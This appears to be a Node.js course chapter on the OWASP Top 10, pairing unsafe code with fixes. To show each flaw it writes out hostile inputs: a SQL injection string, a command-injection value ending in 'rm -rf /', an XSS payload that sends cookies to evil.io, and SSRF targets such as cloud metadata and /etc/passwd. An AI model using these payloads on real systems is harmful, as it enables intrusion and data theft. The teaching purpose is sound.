/*
 * ============================================================
 *  CH 12 - Web Security for Node.js (OWASP Top 10 in Practice)
 * ============================================================
 *
 *  THEORY:
 *  -------
 *  OWASP Top 10 (2021) — the most critical web app risks:
 *  ┌──────┬──────────────────────────────────┬──────────────────────────────────┐
 *  │ A01  │ Broken Access Control            │ check ownership on EVERY request │
 *  │ A02  │ Cryptographic Failures           │ TLS, strong hashing (CH 11)      │
 *  │ A03  │ Injection (SQL, NoSQL, command)  │ parameterised queries, no eval   │
 *  │ A04  │ Insecure Design                  │ threat modelling, rate limits    │
 *  │ A05  │ Security Misconfiguration        │ headers, no stack traces to users│
 *  │ A06  │ Vulnerable Components            │ npm audit, Dependabot            │
 *  │ A07  │ Identification & Auth Failures   │ MFA, session handling (CH 10)    │
 *  │ A08  │ Software & Data Integrity        │ lockfiles, signed artifacts      │
 *  │ A09  │ Logging & Monitoring Failures    │ audit logs, alerts (CH 17)       │
 *  │ A10  │ Server-Side Request Forgery      │ allow-list outbound URLs         │
 *  └──────┴──────────────────────────────────┴──────────────────────────────────┘
 *
 *  DEFENCE IN DEPTH — layers:
 *   validate input → authenticate → authorize → parameterise queries →
 *   encode output → security headers → rate limit → log & monitor
 *
 *  KEY POINTS:
 *  -----------
 *  - Treat ALL input as hostile: body, query, params, headers, cookies, files.
 *  - Validate with schemas (Zod) and REJECT unknown fields.
 *  - Never build SQL/shell commands by string concatenation.
 *  - Express: helmet() for headers, express-rate-limit, cors({ origin: [...] }),
 *    express.json({ limit: "100kb" }).
 * ============================================================
 */

const { execFileSync } = require("node:child_process");

// ─── 1. A03 INJECTION — SQL ──────────────────────────────────

const unsafeQuery = (email) => `SELECT * FROM users WHERE email = '${email}'`;
console.log(unsafeQuery("x' OR '1'='1"));
// Output: SELECT * FROM users WHERE email = 'x' OR '1'='1'   ← returns EVERY user!

// ✅ Parameterised query: the driver sends SQL and values SEPARATELY
const safeQuery = (email) => ({ text: "SELECT * FROM users WHERE email = $1", values: [email] });
console.log(safeQuery("x' OR '1'='1"));
// Output: { text: 'SELECT * FROM users WHERE email = $1', values: [ "x' OR '1'='1" ] }
// (pg: pool.query(text, values) · mysql2: execute(sql, [v]) · Prisma/Drizzle do this for you)

// ─── 2. A03 INJECTION — NoSQL (MongoDB operator injection) ───

const loginBody = JSON.parse('{"email":"admin@x.com","password":{"$ne":null}}');
// db.users.findOne({ email, password }) would match ANY password!
const isPlainString = (v) => typeof v === "string";
console.log("reject operator objects:", !isPlainString(loginBody.password)); // Output: reject operator objects: true

// ─── 3. A03 INJECTION — OS COMMANDS ──────────────────────────

const userFile = "notes.txt; rm -rf /";
// ❌ exec(`cat ${userFile}`)   → the shell runs BOTH commands
// ✅ execFile passes arguments as an array — no shell interpretation
const out = execFileSync(process.execPath, ["-e", "console.log(process.argv[1])", userFile]).toString().trim();
console.log(out); // Output: notes.txt; rm -rf /   (treated as one literal argument)

// ─── 4. A01 BROKEN ACCESS CONTROL (IDOR) ─────────────────────

const invoices = new Map([
  [101, { id: 101, ownerId: "alice", amount: 500 }],
  [102, { id: 102, ownerId: "bob", amount: 900 }],
]);
function getInvoiceUnsafe(user, id) {
  return invoices.get(id); // ❌ any logged-in user can read any invoice by changing the id
}
function getInvoiceSafe(user, id) {
  const inv = invoices.get(id);
  if (!inv || (inv.ownerId !== user.id && user.role !== "admin")) return { status: 404 }; // 404 hides existence
  return { status: 200, inv };
}
const alice = { id: "alice", role: "member" };
console.log(getInvoiceUnsafe(alice, 102).ownerId); // Output: bob   ← data leak
console.log(getInvoiceSafe(alice, 102));           // Output: { status: 404 }

// Mass assignment: never spread the raw body into your model
const body = { name: "Alice", role: "admin", isVerified: true };
const ALLOWED_PROFILE_FIELDS = ["name", "bio", "avatarUrl"];
const safeUpdate = Object.fromEntries(Object.entries(body).filter(([k]) => ALLOWED_PROFILE_FIELDS.includes(k)));
console.log(safeUpdate); // Output: { name: 'Alice' }

// ─── 5. XSS — OUTPUT ENCODING ────────────────────────────────

const escapeHtml = (s) =>
  String(s).replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[c]);
const comment = `<img src=x onerror="fetch('https://evil.io?c='+document.cookie)">`;
console.log(escapeHtml(comment).startsWith("&lt;img")); // Output: true
// Server-rendered HTML: use templating that auto-escapes (React, EJS <%= %>, Handlebars {{ }})

// ─── 6. A05 SECURITY HEADERS (what helmet sets) ──────────────

const securityHeaders = {
  "Content-Security-Policy": "default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none'",
  "Strict-Transport-Security": "max-age=31536000; includeSubDomains",
  "X-Content-Type-Options": "nosniff",
  "Referrer-Policy": "no-referrer",
  "Cross-Origin-Opener-Policy": "same-origin",
};
console.log(Object.keys(securityHeaders).length); // Output: 5
// Also: remove "X-Powered-By: Express" (app.disable("x-powered-by")) and never send stack traces.

// ─── 7. A04 RATE LIMITING — TOKEN BUCKET ─────────────────────

class TokenBucket {
  #buckets = new Map();
  constructor({ capacity, refillPerSec }) {
    Object.assign(this, { capacity, refillPerSec });
  }
  take(key, now = Date.now()) {
    const b = this.#buckets.get(key) ?? { tokens: this.capacity, last: now };
    b.tokens = Math.min(this.capacity, b.tokens + ((now - b.last) / 1000) * this.refillPerSec);
    b.last = now;
    const allowed = b.tokens >= 1;
    if (allowed) b.tokens -= 1;
    this.#buckets.set(key, b);
    return { allowed, retryAfterSec: allowed ? 0 : Math.ceil((1 - b.tokens) / this.refillPerSec) };
  }
}
const loginLimiter = new TokenBucket({ capacity: 5, refillPerSec: 1 / 60 }); // 5 attempts, +1 per minute
const results = Array.from({ length: 7 }, () => loginLimiter.take("ip:1.2.3.4", 0));
console.log(results.map((r) => (r.allowed ? "✓" : `429 (retry ${r.retryAfterSec}s)`)).join(" "));
// Output: ✓ ✓ ✓ ✓ ✓ 429 (retry 60s) 429 (retry 60s)
// Multi-server deployments: keep counters in Redis so all instances share them.

// ─── 8. A10 SSRF — VALIDATE OUTBOUND URLs ────────────────────

const ALLOWED_HOSTS = new Set(["images.example-cdn.com", "api.github.com"]);
function isSafeOutboundUrl(raw) {
  let url;
  try {
    url = new URL(raw);
  } catch {
    return false;
  }
  if (url.protocol !== "https:") return false;
  if (!ALLOWED_HOSTS.has(url.hostname)) return false; // blocks 169.254.169.254 (cloud metadata), localhost, 10.x...
  return true;
}
console.log(
  ["https://api.github.com/users/x", "http://169.254.169.254/latest/meta-data", "https://localhost:6379", "file:///etc/passwd"].map(isSafeOutboundUrl)
);
// Output: [ true, false, false, false ]

// ─── 9. REGEX DoS & PAYLOAD LIMITS ───────────────────────────

const evil = /^(a+)+$/; // catastrophic backtracking on "aaaa...b"
const timeIt = (n) => {
  const t = performance.now();
  evil.test("a".repeat(n) + "b");
  return performance.now() - t;
};
const small = timeIt(12);
const large = timeIt(24); // only 12 more characters...
console.log("24 chars took far longer than 12:", large > small * 10); // Output: 24 chars took far longer than 12: true (exponential!)
// Fixes: simpler patterns, input length limits, libraries like re2, body size limits.

// ─── 10. SECRETS & ERRORS ────────────────────────────────────

const redact = (obj) =>
  JSON.parse(JSON.stringify(obj, (k, v) => (/pass|secret|token|authorization|cookie/i.test(k) ? "[REDACTED]" : v)));
console.log(redact({ user: "ana", password: "p", headers: { authorization: "Bearer x" } }));
// Output: { user: 'ana', password: '[REDACTED]', headers: { authorization: '[REDACTED]' } }

// ─── 11. DEPENDENCIES & SUPPLY CHAIN (reference) ─────────────

/*
   npm audit --omit=dev              known CVEs in prod deps
   npm ci                            install exactly what the lockfile says
   npm config set ignore-scripts true  (consider) block install scripts
   Pin GitHub Actions to commit SHAs; enable Dependabot / Renovate;
   review new deps: maintainers, download count, install scripts, size.
*/
